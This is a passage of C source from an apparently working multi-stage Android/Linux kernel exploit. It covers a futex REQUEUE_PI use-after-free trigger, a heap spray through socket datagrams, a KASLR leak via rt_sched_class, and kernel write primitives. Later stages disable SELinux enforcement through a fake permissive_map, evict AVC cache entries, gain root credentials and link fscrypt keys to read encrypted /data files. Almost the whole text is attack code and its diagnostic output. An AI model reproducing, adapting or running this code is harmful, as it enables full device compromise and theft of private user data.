    pin_cpu(g_s3_waiter_cpu);
    int tid = (int)syscall(__NR_gettid);
    g_s3_t_tid = tid;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    s3_block_signals();
    if (futex6(g_s3_pchain, 6 /*LOCK_PI*/ | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0)) {
        printf("[s3] waiter LOCK_PI(chain) failed errno=%d\n", errno);
        return NULL;
    }
    __atomic_store_n(&g_s3_t_ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 2;
    __atomic_store_n(&g_s3_t_waiting, 1, __ATOMIC_RELEASE);
    long wr = futex6(g_s3_pwait, 11 /*WAIT_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     0, &ts, g_s3_ptarget, 0);
    g_s3_wait_ret = (int)wr;
    g_s3_wait_errno = errno;
    /* CMP_REQUEUE_PI rollback left this task's pi_blocked_on pointing at the
     * stack waiter W.  Stamp W via the IPv4 MCAST copy, then never syscall. */
    s3_touch_fpu();
    s3_touch_fpu();
    /* Drain pending TIF_NEED_RESCHED before stamping: sched_yield() transiently
     * enters __schedule and on a busy CPU often leaves need_resched=1, so the
     * setsockopt return path would __schedule and its frame would clobber W
     * (the stamped waiter) before G's chain reads W->lock.  Repeated getpid
     * drains need_resched (each return schedules if the flag is set). */
    for (int i = 0; i < g_s3_drain_loops; i++) {
        (void)syscall(__NR_getpid);
        s3_cpu_relax();
    }
    s3_build_stamp(g_s3_lock_addr);
    setsockopt(fd, 0 /*IPPROTO_IP*/, 43 /*MCAST_BLOCK_SOURCE*/, g_s3_stamp, 0x108);
    __atomic_store_n(&g_s3_stamped, 1, __ATOMIC_RELEASE);
    for (;;) {
        if (__atomic_load_n(&g_s3_park, __ATOMIC_ACQUIRE))
            for (;;) pause(); /* probe done: sleep so CPU2 is free for next round */
        s3_cpu_relax();
    }
    return NULL;
}

static void *s3_owner_fn(void *arg) {
    (void)arg;
    /* snapshot the round's futex words at thread start (stage-6 reuses these
     * globals for later rounds / the carrier phase while old threads park) */
    uint32_t *p_target = g_s3_ptarget;
    uint32_t *p_chain = g_s3_pchain;
    pin_cpu(3);
    struct sched_attr_min a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a;
    a.sched_policy = 0; /* SCHED_NORMAL */
    a.sched_nice = 0;
    syscall(__NR_sched_setattr, (int)syscall(__NR_gettid), &a, 0);
    if (futex6(p_target, 6 /*LOCK_PI*/ | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0)) {
        printf("[s3] owner LOCK_PI(target) failed errno=%d\n", errno);
        return NULL;
    }
    while (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) usleep(200);
    __atomic_store_n(&g_s3_f_started, 1, __ATOMIC_RELEASE);
    futex6(p_chain, 6 /*LOCK_PI*/ | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0); /* blocks */
    for (;;) sleep(1);
    return NULL;
}

static void *s3_trigger_fn(void *arg) {
    (void)arg;
    pin_cpu(0);
    while (!__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE))
        s3_cpu_relax();
    if (g_trig_delay_ms > 0) usleep(g_trig_delay_ms * 1000);
    struct sched_attr_min t;
    memset(&t, 0, sizeof t);
    t.size = sizeof t;
    t.sched_policy = 3; /* SCHED_BATCH */
    t.sched_nice = 19;
    errno = 0;
    long r = syscall(__NR_sched_setattr, (int)g_s3_t_tid, &t, 0);
    g_s3_trig_ret = (int)r;
    g_s3_trig_errno = errno;
    __atomic_store_n(&g_s3_trig_done, 1, __ATOMIC_RELEASE);
    for (;;) pause();
    return NULL;
}

static int stage3_marker(uint64_t S) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 1;
    g_s3_lock_addr = S + S3_LOCK0;
    g_s3_pc = S + S3_P_OFF;
    g_s3_right = 0;
    g_s3_left = 0;
    g_s3_task = 0;
    g_s3_wait = g_s3_target = g_s3_chain = 0;
    g_s3_t_ready = g_s3_f_started = g_s3_t_waiting = 0;
    g_s3_stamped = g_s3_trig_done = 0;
    g_s3_t_tid = -1;
    pin_cpu(1);
    printf("[s3] marker: S=%#llx lock=%#llx ph=%#llx pc=%#llx waiter_stamp_off=%#x\n",
           (unsigned long long)S, (unsigned long long)(S + S3_LOCK0),
           (unsigned long long)(S + S3_LOCK0 + S3_PH_OFF),
           (unsigned long long)(S + S3_P_OFF), S3_WAITER_IN_STAMP);
    fflush(stdout);
    pthread_t th_t, th_f, th_g;
    pthread_create(&th_t, NULL, s3_waiter_fn, NULL);
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) {
        printf("[s3] waiter thread not ready\n");
        free(buf);
        return 2;
    }
    pthread_create(&th_f, NULL, s3_owner_fn, NULL);
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE)) {
        printf("[s3] owner thread not started\n");
        free(buf);
        return 2;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    usleep(20000);
    pthread_create(&th_g, NULL, s3_trigger_fn, NULL);
    errno = 0;
    long rr = futex6(&g_s3_wait, 12 /*CMP_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     1, (void *)1, &g_s3_target, 0);
    int rre = errno;
    printf("[s3] CMP_REQUEUE_PI ret=%ld errno=%d t=%llums\n", rr, rre,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    /* T's FUTEX_WAIT_REQUEUE_PI returns only when its 2 s timeout expires
     * (futex_requeue's EDEADLK path clears q.rt_waiter and leaves T asleep;
     * T->pi_blocked_on stays dangling because remove_waiter() cleared the
     * requeuer's pi_blocked_on instead).  Allow 8 s. */
    for (int i = 0; i < 8000 && !__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    int stamped = __atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE);
    printf("[s3] waiter wait_ret=%d wait_errno=%d stamped=%d t_tid=%d t=%llums\n",
           g_s3_wait_ret, g_s3_wait_errno, stamped, g_s3_t_tid,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!stamped) {
        printf("[s3] stamp timeout -> no trigger (safe)\n");
        fflush(stdout);
        free(buf);
        return 4;
    }
    for (int i = 0; i < 1000 && !__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    printf("[s3] trigger done=%d ret=%d errno=%d t=%llums\n",
           __atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE), g_s3_trig_ret,
           g_s3_trig_errno, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE)) {
        /* G is stuck inside rt_mutex_adjust_prio_chain: the trylock on
         * S+0x500 kept failing, i.e. page S is NOT our dgram page (stale
         * lock->wait_lock != 0).  The chain retries with T's pi_lock
         * released; killing T (exit_group kills every thread) clears
         * T->pi_blocked_on and lets G fall out of the retry loop. */
        printf("[s3] TRIGGER HANG (S not ours?); exit_group to release G\n");
        fflush(stdout);
        usleep(20000);
        _exit(5);
    }
    usleep(30000);
    int found = 0;
    /* The fake lock sits at S+0x500 = page 0 of the reclaimed order-3 slab;
     * every page of that slab holds one of our dgrams, so page 0's dgram is
     * what shows ph->rb_right=W.  Scan burst sockets (1 dgram each) and the
     * first dgram of each spray socket. */
    for (int pass = 0; pass < 2; pass++) {
        int ns = pass ? g_spray_socks : g_burst_socks;
        for (int i = 0; i < ns; i++) {
            int fd = pass ? g_sv[i][1] : g_bv[i][1];
            ssize_t n = recv(fd, buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
            if (n != (ssize_t)SPRAY_LEN) continue;
            uint64_t ph_r = *(uint64_t *)(buf + S3_LOCK0 + S3_PH_OFF + 8);
            if (ph_r) {
                uint32_t idx = *(uint32_t *)(buf + RC_IDX_OFF);
                uint64_t lroot = *(uint64_t *)(buf + S3_LOCK0 + 0x08);
                uint64_t llm = *(uint64_t *)(buf + S3_LOCK0 + 0x10);
                printf("[s3] MARKER %s[%d] idx=%u ph_right=%#llx lock_root=%#llx lock_leftmost=%#llx\n",
                       pass ? "spray" : "burst", i, idx,
                       (unsigned long long)ph_r, (unsigned long long)lroot,
                       (unsigned long long)llm);
                if (g_s3_s0 < 0) g_s3_s0 = pass ? (10000 + i) : i;
                found++;
            }
        }
    }
    printf("[s3] marker scan done found=%d s0=%d t=%llums\n", found, g_s3_s0,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    free(buf);
    return found ? 0 : 3;
}

/* Trigger the chain with the fake owner inside S; read S back for the
 * rt_sched_class pointer that rt_mutex_setprio wrote to P+0xb0 (+ W). */
static int stage3_oracle(uint64_t S) {
    uint8_t *buf = malloc(SPRAY_LEN);
    if (!buf) return 1;
    g_s3_s0 = -1;
    pin_cpu(1);
    if (g_verify_s) {
        /* ---- pre-flight: safe owner=0 chain must write ph.r=W into S ----
         * If S is not our dgram page the chain only spins on the fake lock
         * (trigger hang) -> PROBE_FAIL + _exit(5), no panic, no oracle. */
        int saved_delay = g_trig_delay_ms;
        g_trig_delay_ms = 0;
        s3_reset_round(&g_s3_wait, &g_s3_target, &g_s3_chain);
        g_s3_lock_addr = S + S3_LOCK0;
        g_s3_pc = S + S3_P_OFF;
        g_s3_right = g_s3_left = 0;
        g_s3_task = 0;
        g_s3_prio = 139;
        printf("[s3p] verify probe: S=%#llx lock=%#llx owner=0 t=%llums\n",
               (unsigned long long)S, (unsigned long long)(S + S3_LOCK0),
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        pthread_t pt, pf, pg;
        pthread_create(&pt, NULL, s3_waiter_fn, NULL);
        for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE); i++)
            usleep(1000);
        if (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) {
            printf("[s3p] PROBE_FAIL waiter not ready\n");
            fflush(stdout);
            free(buf);
            return 2;
        }
        pthread_create(&pf, NULL, s3_owner_fn, NULL);
        for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE); i++)
            usleep(1000);
        if (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE)) {
            printf("[s3p] PROBE_FAIL owner not started\n");
            fflush(stdout);
            free(buf);
            return 2;
        }
        for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE); i++)
            usleep(1000);
        usleep(20000);
        pthread_create(&pg, NULL, s3_trigger_fn, NULL);
        errno = 0;
        long prr = futex6(&g_s3_wait, 12 /*CMP_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                          1, (void *)1, &g_s3_target, 0);
        int prre = errno;
        printf("[s3p] CMP_REQUEUE_PI ret=%ld errno=%d t=%llums\n", prr, prre,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        for (int i = 0; i < 8000 && !__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE); i++)
            usleep(1000);
        if (!__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE)) {
            printf("[s3p] PROBE_FAIL stamp timeout t=%llums (exit 5)\n",
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
            usleep(20000);
            _exit(5);
        }
        for (int i = 0; i < 1500 && !__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE); i++)
            usleep(1000);
        if (!__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE)) {
            printf("[s3p] PROBE_FAIL trigger hang => S page NOT ours (exit 5) t=%llums\n",
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
            usleep(20000);
            _exit(5);
        }
        printf("[s3p] probe trigger done=%d ret=%d errno=%d t=%llums\n",
               __atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE), g_s3_trig_ret,
               g_s3_trig_errno, (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        int phit = 0;
        for (int pass = 0; pass < 2 && phit < 8; pass++) {
            int ns = pass ? g_spray_socks : g_burst_socks;
            for (int i = 0; i < ns; i++) {
                int fd = pass ? g_sv[i][1] : g_bv[i][1];
                ssize_t n = recv(fd, buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
                if (n != (ssize_t)SPRAY_LEN) continue;
                uint64_t pr = *(uint64_t *)(buf + S3_LOCK0 + S3_PH_OFF + 8);
                if (pr) {
                    printf("[s3p] PROBE_HIT %s[%d] ph_right=%#llx t=%llums\n",
                           pass ? "spray" : "burst", i, (unsigned long long)pr,
                           (unsigned long long)(now_ms() - g_t0));
                    fflush(stdout);
                    phit++;
                    if (phit >= 8) break;
                }
            }
        }
        if (!phit) {
            printf("[s3p] PROBE_FAIL chain returned but no write in S (exit 6) t=%llums\n",
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
            usleep(20000);
            _exit(6);
        }
        printf("[s3p] PROBE_OK S is ours (hits=%d) -> park probe waiter, run oracle t=%llums\n",
               phit, (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        g_s3_park = 1;
        usleep(100000);
        g_trig_delay_ms = saved_delay;
    }
    /* ---- oracle round: fresh futex words so the parked probe trio is inert ---- */
    s3_reset_round(&g_s3_wait2, &g_s3_target2, &g_s3_chain2);
    g_s3_lock_addr = S + S3O_OLOCK_OFF;
    g_s3_pc = S + S3_P_OFF;
    g_s3_right = 0;
    g_s3_left = 0;
    g_s3_task = S + S3O_A_OFF;
    g_s3_prio = (g_oracle_mode == 3) ? 120 : 139;
    printf("[s3o] oracle(mode=%d): S=%#llx P=%#llx A=%#llx lock=%#llx ph=%#llx pc=%#llx oldcls=%#llx\n",
           g_oracle_mode,
           (unsigned long long)S, (unsigned long long)(S + S3O_OWNER_OFF),
           (unsigned long long)(S + S3O_A_OFF),
           (unsigned long long)(S + S3O_OLOCK_OFF),
           (unsigned long long)(S + S3O_OLOCK_OFF + S3O_PH_OFF),
           (unsigned long long)(S + S3_P_OFF),
           (unsigned long long)(S + S3O_OLDCLS_OFF));
    fflush(stdout);
    pthread_t th_t, th_f, th_g;
    pthread_create(&th_t, NULL, s3_waiter_fn, NULL);
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_t_ready, __ATOMIC_ACQUIRE)) {
        printf("[s3o] waiter thread not ready\n");
        free(buf);
        return 2;
    }
    pthread_create(&th_f, NULL, s3_owner_fn, NULL);
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    if (!__atomic_load_n(&g_s3_f_started, __ATOMIC_ACQUIRE)) {
        printf("[s3o] owner thread not started\n");
        free(buf);
        return 2;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_t_waiting, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    usleep(20000);
    pthread_create(&th_g, NULL, s3_trigger_fn, NULL);
    errno = 0;
    long rr = futex6(&g_s3_wait2, 12 /*CMP_REQUEUE_PI*/ | FUTEX_PRIVATE_FLAG,
                     1, (void *)1, &g_s3_target2, 0);
    int rre = errno;
    printf("[s3o] CMP_REQUEUE_PI ret=%ld errno=%d t=%llums\n", rr, rre,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    for (int i = 0; i < 8000 && !__atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE); i++)
        usleep(1000);
    int stamped = __atomic_load_n(&g_s3_stamped, __ATOMIC_ACQUIRE);
    printf("[s3o] waiter wait_ret=%d wait_errno=%d stamped=%d t_tid=%d t=%llums\n",
           g_s3_wait_ret, g_s3_wait_errno, stamped, g_s3_t_tid,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!stamped) {
        printf("[s3o] stamp timeout -> no trigger (safe)\n");
        fflush(stdout);
        free(buf);
        return 4;
    }
    for (int i = 0; i < 3000 && !__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE); i++) {
        usleep(1000);
        if ((i % 500) == 499) {
            printf("[s3o] hb waiting trigger i=%d done=%d t=%llums\n", i,
                   __atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE),
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
        }
    }
    printf("[s3o] trigger done=%d ret=%d errno=%d t=%llums\n",
           __atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE), g_s3_trig_ret,
           g_s3_trig_errno, (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    if (!__atomic_load_n(&g_s3_trig_done, __ATOMIC_ACQUIRE)) {
        printf("[s3o] TRIGGER HANG (S not ours?); exit_group to release G\n");
        fflush(stdout);
        usleep(20000);
        _exit(5);
    }
    usleep(30000);
    int found = 0, bad = 0;
    for (int pass = 0; pass < 2; pass++) {
        int ns = pass ? g_spray_socks : g_burst_socks;
        for (int i = 0; i < ns; i++) {
            int fd = pass ? g_sv[i][1] : g_bv[i][1];
            ssize_t n = recv(fd, buf, SPRAY_LEN, MSG_PEEK | MSG_DONTWAIT);
            if (n != (ssize_t)SPRAY_LEN) continue;
            uint64_t cls = *(uint64_t *)(buf + S3O_OWNER_OFF + X27_TASK_SCHED_CLASS_OFF);
            if (!cls) continue;
            uint32_t idx = *(uint32_t *)(buf + RC_IDX_OFF);
            uint64_t magic = *(uint64_t *)(buf + RC_MAGIC_OFF);
            uint64_t magicS = *(uint64_t *)(buf + RC_MAGIC_OFF + 8);
            uint32_t pr = *(uint32_t *)(buf + S3O_OWNER_OFF + X27_TASK_PRIO_OFF);
            uint32_t orq = *(uint32_t *)(buf + S3O_OWNER_OFF + X27_TASK_ON_RQ_OFF);
            uint32_t usg = *(uint32_t *)(buf + S3O_OWNER_OFF + X27_TASK_USAGE_OFF);
            uint64_t ptop = *(uint64_t *)(buf + S3O_OWNER_OFF + X27_TASK_PI_TOP_TASK_OFF);
            uint64_t proot = *(uint64_t *)(buf + S3O_OWNER_OFF + X27_TASK_PI_WAITERS_OFF);
            uint64_t plm = *(uint64_t *)(buf + S3O_OWNER_OFF + X27_TASK_PI_WAITERS_LM_OFF);
            uint64_t lleft = *(uint64_t *)(buf + S3O_OLOCK_OFF + 0x10);
            uint64_t phl = *(uint64_t *)(buf + S3O_OLOCK_OFF + S3O_PH_OFF + 0x10);
            uint64_t phr = *(uint64_t *)(buf + S3O_OLOCK_OFF + S3O_PH_OFF + 0x08);
            int show = (bad < 4);
            if (show)
                printf("[s3o] HIT %s[%d] idx=%u magic=%#llx/%#llx cls=%#llx prio=%u on_rq=%u usage=%u pi_top=%#llx pi_root=%#llx pi_lm=%#llx lock_lm=%#llx ph_l=%#llx ph_r=%#llx\n",
                       pass ? "spray" : "burst", i, idx,
                       (unsigned long long)magic, (unsigned long long)magicS,
                       (unsigned long long)cls, pr, orq, usg,
                       (unsigned long long)ptop, (unsigned long long)proot,
                       (unsigned long long)plm, (unsigned long long)lleft,
                       (unsigned long long)phl, (unsigned long long)phr);
            if (cls > 0xFFFFFF8000000000ULL) {
                uint64_t slide = cls - X27_RT_SCHED_CLASS;
                int aligned = ((slide & (X27_KASLR_SLIDE_ALIGN - 1)) == 0);
                if (show || aligned)
                    printf("[s3o] rt_sched_class=%#llx link=%#llx slide=%#llx 2M=%d\n",
                           (unsigned long long)cls,
                           (unsigned long long)X27_RT_SCHED_CLASS,
                           (unsigned long long)slide, aligned);
                if (aligned && slide <= 0x1fffe00000ULL) {  /* X27: kaslr_early_init mask 0x1fffe00000 */
                    uint64_t W = lleft ? lleft : phl;
                    printf("[s3o] SLIDE OK: slide=%#llx (%llu MB) W=%#llx\n"
                           "[s3o] derived: init_cred=%#llx init_task=%#llx rsc_native_time=%#llx misc_list=%#llx fair_sched_class=%#llx\n",
                           (unsigned long long)slide,
                           (unsigned long long)(slide >> 20),
                           (unsigned long long)W,
                           (unsigned long long)(X27_INIT_CRED + slide),
                           (unsigned long long)(X27_INIT_TASK + slide),
                           (unsigned long long)(X27_RSC_NATIVE_TIME + slide),
                           (unsigned long long)(X27_MISC_LIST + slide),
                           (unsigned long long)(X27_FAIR_SCHED_CLASS + slide));
                    found = 2;
                } else if (!found) {
                    found = 1;
                }
            } else if (!found) {
                found = 1;
            }
            bad++;
        }
    }
    printf("[s3o] oracle scan done found=%d hits=%d t=%llums\n", found, bad,
           (unsigned long long)(now_ms() - g_t0));
    fflush(stdout);
    free(buf);
    return found ? 0 : 3;
}


/* ===================== stage 6: write primitives + task leak =====================
 * Same chain trigger as stage 3, but the stamped waiter's tree fields drive
 * rb_erase_cached(waiter, &lock->waiters) into one of three write shapes
 * (see docs: rb_erase_cached @ 0xffffff8009307a68):
 *
 *  leaf-zero (right=0,left=0, w0=pc, pc bit0=0 i.e. "red"):
 *      *(pc+8) = 0 ; no collateral (ret via 7c0c -> tbz w10,#0 -> 7e94)
 *      needs *(pc+0x10) != waiter (always true for our targets)
 *  right (right=R!=0,left=0, w0=pc):
 *      *(pc+8) = R ; *(R) = w0(pc)   (collateral)
 *  left  (right=0,left=L!=0, w0=PC):
 *      *(L) = PC ; then *(PC+8 or PC+0x10) = L   (side write near PC)
 *      (branch picks PC+0x10 only if *(PC+0x10)==waiter; we keep it !=)
 *
 * Every round uses its own fake rt_mutex at S+s6_slots[i] (owner=0, ph prio 0,
 * leftmost=ph).  After the chain the lock tree has ph->rb_right = waiter, so
 * MSG_PEEK of the S dgram yields the current waiter address E-0x190.
 * ---------------------------------------------------------------------------- */
#define S6_NSLOT        8
static const uint32_t s6_slots[S6_NSLOT] = {
    0x920u, 0xA80u, 0xB00u, 0xB80u, 0xCA0u, 0xD20u, 0xDA0u, 0x700u
};
#define S6_MAGIC_L      0xE30u
#define S6_MAGIC_R      0xE50u
#define S6_MAGIC_Z      0xE70u
#define S6_MAGIC_L_VAL  0x1122334455667788ULL
#define S6_MAGIC_L2_VAL 0x99AABBCCDDEEFF11ULL
#define S6_MAGIC_R2_VAL 0x0BADF00DDEADBEEFULL
#define S6_MAGIC_Z_VAL  0xA5A5A5A55A5A5A5AULL
#define S6_MAGIC_Z2_VAL 0x123456789ABCDEF0ULL
/* ctl_table entry "boot_id" @ 0xffffff800a10d8c8, .data field @ +8 */
#define X27_BOOTID_DATA 0xFFFFFF800A10D8D0ULL

/* ---- stage 6d: SELinux permissive_map --------------------------------------
 * Free S-page area (avoid: P fields 0x60/0x7c/0x9c..0xb0/0x450/0x668/0x6a0/
 * 0x850/0x860/0x8f0..0x920, A=0x600 prio=0x6a0, S3_P_OFF 0x200 used as the
 * stamped parent in probe/oracle rounds (writes 0x208!), probe lock 0x500..0x574,
 * slots 0x700..0xE14, magic 0xE30..0xE80, RC_MAGIC 0x300).
 * Fake ebitmap_node (0x40 bytes): next@+0, maps[6]@+8, startbit@+0x38.
 * startbit = 679 (X27 kernel type) -> window 679..1062 covers kernel=679
 * (maps[0] bit 0) and shell=1054 (maps[5] bit 55). */
#define S6D_EBM_OFF     0x100u   /* fake ebitmap_node (0x100..0x13F) */
#define S6D_SCR_OFF     0x180u   /* W2 right-value side-write landing (8 bytes) */
#define S6D_W1_SLOT     0x580u   /* fresh lock for W1 (0x580..0x5F4) */
#define S6D_W1B_SLOT    0x780u   /* fresh lock for W1b (0x780..0x7F4) */
#define S6D_W2_SLOT     0x870u   /* fresh lock for W2 (0x870..0x8E4) */
#define S6D_STARTBIT    ((uint64_t)X27_TYPE_KERNEL)
/* stage 6e: evict the stale AVC node for (kernel,kernel,capability).
 * A capability check executed in kernel domain before the permissive_map was
 * installed (e.g. by a kernel thread at boot) leaves an avc_entry with
 * avd.allowed lacking CAP_DAC_OVERRIDE/READ_SEARCH and avd.flags=0.  Later
 * checks hit that cached entry and are denied regardless of permissive_map.
 * avc_lookup: slot = (ssid ^ (tsid<<2) ^ (tclass<<4)) & 0x1ff, head at
 * avc_cache + slot*8; zeroing the head makes the next lookup a cache miss
 * and security_compute_av() recomputes with the permissive bit set.
 * tclass for setgroups() on init_cred (user_ns=init_user_ns -> initns=1,
 * cap<32) is SECCLASS_CAPABILITY=5 (kernel avc table 0xffffff800a09af28
 * entry 5), NOT 58 (cap_userns).  hash = 1^4^(5<<4) = 85 -> slot 0x2a8. */
#define S6E_LOCK_SLOT   0x320u   /* free area: RC_MAGIC 0x300..0x310, RC_IDX 0x3F8 */
#define S6E_CAP_HASH    ((X27_INIT_SID_KERNEL ^ (X27_INIT_SID_KERNEL << 2) ^ \
                          (X27_SECCLASS_CAPABILITY << 4)) & 0x1ffu)

static int g_root_mode = 0;
static int g_root_leak = 0;
static uint64_t g_s6_slide = 0;
static int g_s6_sfd = -1;
static uint64_t g_s6_last_waiter = 0;
static uint64_t g_s6_combo_waiter = 0;
static uint64_t g_s6_task = 0;
static int g_s6_nrounds = 0;
static uint32_t g_s6_rw[32][3];
static uint32_t g_s6_cwait, g_s6_ctarget, g_s6_cchain;
static volatile int g_s6_carrier_cmd = 0;
static volatile int g_s6_carrier_done = 0;
static volatile int g_s6_carrier_err = 0;
static volatile int g_s6_rootgo = 0, g_s6_t_done = 0;
static volatile int g_s6_t_uid = -1, g_s6_t_euid = -1, g_s6_t_gid = -1;
static volatile int g_s6_t_suid_ret = -99, g_s6_t_suid_err = 0;

/* ---- stage 7: fscrypt keyring handoff + root T agent ----------------------
 * T (carrier thread, cred = copy of init_cred made by its setuid(0), pid 0,
 * kernel domain which is permissive via stage 6d) creates its own session
 * keyring K2 and opens perms; main (shell creds) uses KEYCTL_SEARCH from its
 * own session keyring (possessor view) / KEYCTL_LINK to link the shell
 * fscrypt keyring (which contains the logon keys) into K2.  T then probes
 * /data paths before/after to prove CE storage becomes readable.
 * T stays in s7_t_loop() forever as a root agent for later broker stages. */
#define S7_MAX_KEY      16
struct s7_probe_res {
    int ret;            /* 0 = open/opendir ok, -1 = failed */
    int err;            /* errno of failed open/opendir */
    int len;            /* read bytes (file) or entry count (dir), -1 on error */
    char buf[160];      /* file head or comma-joined first entries */
};
static volatile int g_s7_cmd = 0;        /* 1 = keyprep, 2 = verify after link */
static volatile int g_s7_prep_done = 0;
static volatile int g_s7_verify_done = 0;
static volatile int g_s7_k2 = -1;
static volatile int g_s7_n = 0;
static int32_t g_s7_ser[S7_MAX_KEY];
static int g_s7_drc[S7_MAX_KEY], g_s7_derr[S7_MAX_KEY];
static char g_s7_type[S7_MAX_KEY][32];
static char g_s7_desc[S7_MAX_KEY][128];
static int g_s7_search[S7_MAX_KEY][3], g_s7_search_err[S7_MAX_KEY][3];
static int g_s7_mlink[S7_MAX_KEY], g_s7_mlink_err[S7_MAX_KEY];
static int g_s7_t_sess = -1, g_s7_t_read_n = -1, g_s7_t_childn = -1;
static int32_t g_s7_t_child[S7_MAX_KEY];
static int g_s7_uid = -1, g_s7_euid = -1, g_s7_gid = -1;
static char g_s7_ctx[64];
static struct s7_probe_res g_s7_pre[3], g_s7_post[3];
static const char *const g_s7_paths[3] = {
    "/data/system/packages.xml", "/data/data", "/data/misc/vold"
};
/* CE/fscrypt proof: head of a regular file under /data/data read before and
 * after the fscrypt keys are linked into T's session keyring. */
static struct s7_probe_res g_s7_ce_pre, g_s7_ce_post;
static char g_s7_ce_pre_path[256], g_s7_ce_post_path[256];
static int g_s7_ce_pre_plain = 0, g_s7_ce_post_plain = 0;
#define S7_MAX_TREE 32
static int g_s7_ntree = 0;
static int32_t g_s7_tree_ser[S7_MAX_TREE];
static int g_s7_tree_lvl[S7_MAX_TREE];
static int g_s7_tree_sr[S7_MAX_TREE][3], g_s7_tree_sre[S7_MAX_TREE][3];
static int g_s7_tree_lr[S7_MAX_TREE], g_s7_tree_lre[S7_MAX_TREE];
static int g_s7_fsuid = -1;
static uint32_t g_s7_capeff0 = 0, g_s7_capeff1 = 0;
static int g_s7_rq = -2, g_s7_rq_err = 0;
static int g_s7_suid_ret = -99, g_s7_suid_err = 0;
static int g_s7_sg_ret[3] = {-99, -99, -99}, g_s7_sg_err[3] = {0, 0, 0};
static int g_s7_t_search[6], g_s7_t_search_err[6];
static int g_s7_t_ntree = 0;
static int32_t g_s7_t_tree[S7_MAX_KEY];
static int s7_parse_describe(const char *d, char *type, size_t tn, char *desc,
                             size_t dn) {
    const char *p1 = strchr(d, ';');
    const char *p2 = p1 ? strchr(p1 + 1, ';') : NULL;
    const char *p3 = p2 ? strchr(p2 + 1, ';') : NULL;
    const char *p4 = p3 ? strchr(p3 + 1, ';') : NULL;
    type[0] = 0;
    desc[0] = 0;
    if (!p1) return -1;
    size_t tl = (size_t)(p1 - d);
    if (tl >= tn) tl = tn - 1;
    memcpy(type, d, tl);
    type[tl] = 0;
    if (p4 && p4[1]) {
        strncpy(desc, p4 + 1, dn - 1);
        desc[dn - 1] = 0;
    }
    return 0;
}

static void s6_build_payload(uint8_t *pg, uint64_t S) {
    s3o_build_payload(pg, S);   /* oracle layout + optional probe lock */
    for (int i = 0; i < S6_NSLOT; i++)
        s3_put_lock(pg, S, s6_slots[i], 0, 0);
    *(uint64_t *)(pg + S6_MAGIC_L) = S6_MAGIC_L_VAL;
